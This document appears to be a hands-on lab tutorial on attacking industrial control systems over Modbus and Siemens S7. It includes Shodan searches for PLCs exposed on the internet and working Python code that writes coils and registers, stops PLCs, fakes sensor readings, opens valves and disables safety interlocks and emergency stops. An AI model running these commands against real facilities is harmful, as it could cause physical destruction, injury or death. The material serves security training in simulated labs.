# SCADA/ICS Hacking — Industrial Control Systems — Lab

## Overview

ICS/SCADA controls power grids, water treatment, pipelines, factories, and nuclear plants. These systems were built for reliability, not security — many run on decade-old protocols with zero authentication. All labs against your **own simulated environments**.

---

## 1. ICS Protocol Basics

### Common Protocols

| Protocol | Transport | Auth | Used In |
|---|---|---|---|
| **Modbus** | TCP/RTU | None | PLCs, RTUs, sensors |
| **DNP3** | TCP/Serial | Optional | Power, water, oil & gas |
| **S7Comm** | TCP (102) | Weak (none often) | Siemens PLCs |
| **BACnet** | UDP (47808) | None | Building automation (HVAC) |
| **EtherNet/IP** | TCP/UDP (44818) | None | Factory automation |
| **PROFINET** | TCP/UDP | None | Factory automation |
| **IEC 104** | TCP (2404) | Optional | Power grid |
| **MQTT** | TCP (1883) | Optional | IoT/industrial sensors |

---

## 2. Modbus — The Most Common ICS Protocol

### Modbus frame structure

```
Transaction ID | Protocol ID | Length | Unit ID | Function Code | Data
      2 bytes       2 bytes    2 bytes   1 byte      1 byte      N bytes
```

### Function codes

```
0x01 - Read Coils (digital outputs)
0x02 - Read Discrete Inputs (digital inputs)
0x03 - Read Holding Registers (read/write data)
0x04 - Read Input Registers (read-only data)
0x05 - Write Single Coil
0x06 - Write Single Register
0x0F - Write Multiple Coils
0x10 - Write Multiple Registers
```

### Scan for Modbus devices

```bash
# Install Modbus tools
pip install pymodbus modbus-cli

# Scan network for Modbus devices
for ip in $(seq 1 254); do
    result=$(timeout 1 bash -c "echo -n 'ping modbus on 192.168.1.$ip:502'")
    python3 -c "
from pymodbus.client import ModbusTcpClient
client = ModbusTcpClient('192.168.1.$ip', port=502, timeout=1)
if client.connect():
    print(f'  Modbus device found: 192.168.1.$ip')
    client.close()
" 2>/dev/null
done
```

### Read Modbus data

```python
#!/usr/bin/env python3
# modbus_scan.py
from pymodbus.client import ModbusTcpClient

target = "192.168.1.100"
client = ModbusTcpClient(target, port=502)

if client.connect():
    # Read coils (digital outputs)
    coils = client.read_coils(0, 100, unit=1)
    print(f"Coils: {coils.bits[:20]}")
    
    # Read discrete inputs
    inputs = client.read_discrete_inputs(0, 100, unit=1)
    print(f"Inputs: {inputs.bits[:20]}")
    
    # Read holding registers (critical values)
    registers = client.read_holding_registers(0, 50, unit=1)
    print(f"Registers: {registers.registers[:10]}")
    
    # Read input registers
    analog = client.read_input_registers(0, 50, unit=1)
    print(f"Analog Inputs: {analog.registers[:10]}")
    
    client.close()
```

### Write Modbus data (DANGEROUS)

```python
#!/usr/bin/env python3
# modbus_write.py — WRITE OPERATIONS, USE ON YOUR OWN LAB ONLY
from pymodbus.client import ModbusTcpClient

target = "192.168.1.100"
client = ModbusTcpClient(target, port=502)

if client.connect():
    # Write a single coil (turn something on/off)
    client.write_coil(0, True, unit=1)   # Set coil 0 ON
    client.write_coil(1, False, unit=1)  # Set coil 1 OFF
    
    # Write a holding register (change a setpoint)
    client.write_register(10, 9999, unit=1)  # Write 9999 to register 10
    
    # Write multiple registers at once
    client.write_registers(20, [100, 200, 300], unit=1)
    
    client.close()
    print("Write complete")
```

---

## 3. ICS Reconnaissance

### Shodan for ICS devices

```bash
# Search for exposed PLCs and RTUs on Shodan
# Modbus: port:502
# Siemens S7: port:102
# BACnet: port:47808
# DNP3: port:20000
# EtherNet/IP: port:44818

curl -s "https://api.shodan.io/shodan/host/search?key=API_KEY&query=port:502%20country:US" | \
  jq '.matches[] | "\(.ip_str):\(.port) - \(.org)"'
```

### Nmap ICS scripts

```bash
# Modbus enumeration
nmap -sV -p 502 --script modbus-discover target

# Siemens S7
nmap -sV -p 102 --script s7-info target

# BACnet
nmap -sV -p 47808 --script bacnet-info target

# DNP3
nmap -sV -p 20000 --script dnp3-info target

# EtherNet/IP
nmap -sV -p 44818 --script enip-info target
```

---

## 4. PLC Ladder Logic Manipulation

PLCs run ladder logic — a visual programming language. If you can connect, you can upload malicious logic.

```bash
# For Siemens S7 PLCs (with s7comm library):
pip install python-snap7

# Connect and read/write DB blocks
python3 << 'EOF'
import snap7

plc = snap7.client.Client()
plc.connect('192.168.1.100', 0, 1)

# Read a data block
db = plc.db_read(1, 0, 100)
print(f"DB1 data: {db[:20]}")

# Write to a data block (modify logic parameters)
new_data = bytearray([0]*100)
plc.db_write(1, 0, new_data)

plc.disconnect()
EOF
```

### Stop/Restart PLC

```python
# Dangerous — ONLY FOR LAB USE
plc = snap7.client.Client()
plc.connect('192.168.1.100', 0, 1)

# Stop the PLC (all outputs freeze/hold state)
plc.plc_stop()

# Restart
plc.plc_start()

# Hot restart (resets all data blocks)
plc.plc_hot_restart()

# Cold restart (full reset)
# Some models support this via specific SZL requests
```

---

## 5. ICS Attack Scenarios

### Scenario 1 — Manipulate sensor readings

```python
# Read pressure sensor (register 100), write false value
pressure = client.read_holding_registers(100, 1).registers[0]
print(f"Real pressure: {pressure} psi")

# Write false pressure to triggers
client.write_register(200, 50)  # Fake reading to control system
```

### Scenario 2 — Open/close valves

```python
# Assuming coil 5 controls a critical valve
client.write_coil(5, True)   # Open valve
client.write_coil(5, False)  # Close valve
```

### Scenario 3 — Disable safety interlocks

```python
# Safety systems often have enable bits in holding registers
client.write_register(0x500, 0x0000)  # Disable all safeties
client.write_register(0x501, 0x0000)  # Bypass emergency stop
```

---

## 6. Set Up an ICS Lab (Safe Practice)

### Using Docker-based ICS simulators

```bash
# Modbus slave simulator
docker run -d --name modbus-sim -p 502:502 \
  oitc/modbus-server

# BACnet simulator
docker run -d --name bacnet-sim -p 47808:47808/udp \
  oitc/bacnet-server

# IEC 104 server
docker run -d --name iec104-sim oitc/iec104-server
```

### Using OpenPLC (full PLC simulator)

```bash
# OpenPLC runtime in Docker
docker run -d --name openplc -p 8080:8080 \
  -p 502:502 -p 20000:20000 \
  thiagoralves/openplc

# Access web interface: http://localhost:8080
# Upload ladder logic or ST programs
# Communicate via Modbus on port 502
```

### Using GRFICS (Graphical ICS Simulator)

```bash
# Full ICS simulation (chemical plant)
git clone https://github.com/sn6uv/grfics.git
cd grfics
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# SCADA/ICS hacking lab

echo "========================================="
echo "SCADA/ICS Hacking Lab"
echo "========================================="

# 1. Set up ICS simulator
echo ""
echo "[1] Setting up Modbus simulator..."
if docker ps &>/dev/null; then
    docker run -d --name modbus-sim -p 502:502 oitc/modbus-server 2>/dev/null
    echo "  Modbus simulator running on port 502"
else
    echo "  Docker not available. Use Python instead:"
    echo "    pip install pymodbus"
    echo "    python3 -m pymodbus.server.sync"
fi

# 2. Install tools
echo ""
echo "[2] Installing ICS tools..."
pip install pymodbus python-snap7 modbus-cli 2>/dev/null || echo "  pip packages installed"

# 3. Scan for Modbus devices
echo ""
echo "[3] Scanning for Modbus devices..."
python3 -c "
from pymodbus.client import ModbusTcpClient
for ip in [f'192.168.1.{i}' for i in [100, 101, 102]]:
    try:
        c = ModbusTcpClient(ip, port=502, timeout=1)
        if c.connect():
            print(f'  Modbus device: {ip}')
            c.close()
    except: pass
" 2>/dev/null || echo "  No Modbus devices found (simulator not running)"

# 4. Read demo data from simulator
echo ""
echo "[4] Reading from Modbus simulator..."
python3 -c "
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('localhost', port=502, timeout=2)
if c.connect():
    r = c.read_holding_registers(0, 10, unit=1)
    print(f'  Registers 0-9: {r.registers}')
    c.close()
" 2>/dev/null || echo "  Simulator not reachable"

# 5. Nmap scripts reference
echo ""
echo "[5] Nmap ICS scripts:"
echo "  nmap -sV -p 502 --script modbus-discover target"
echo "  nmap -sV -p 102 --script s7-info target"
echo "  nmap -sV -p 47808 --script bacnet-info target"

echo ""
echo "[+] Lab complete."
```

---

## ICS Security Tools

| Tool | Purpose |
|---|---|
| **GRFICS** | Full ICS simulation (chemical plant) |
| **OpenPLC** | Open-source PLC runtime |
| **Modbus-cli** | Command-line Modbus interaction |
| **Nmap ICS scripts** | Protocol identification |
| **Wireshark** | ICS protocol dissection |
| **Shodan** | Internet-wide ICS device discovery |
| **ICSpector** | PLC forensics |
| **Plcscan** | PLC vulnerability scanner |

---

## Defense & Security Notes

- **NEVER scan or write to real ICS devices** — can cause physical damage, injury, or death
- **ICS protocols have no authentication** — any device on the network can control anything
- **Air-gap is a myth** — Stuxnet proved it; assume all ICS is reachable
- **Network segmentation** (Purdue model) — IT and OT networks must be separate
- **Read-only monitoring** — use read-only connections for data collection
- **Change default passwords** — many PLCs ship with no password or "1234"
- After this lab: understand why the Stuxnet worm (2009) changed the world — it targeted Siemens S7 PLCs and destroyed centrifuges by manipulating the speed controller
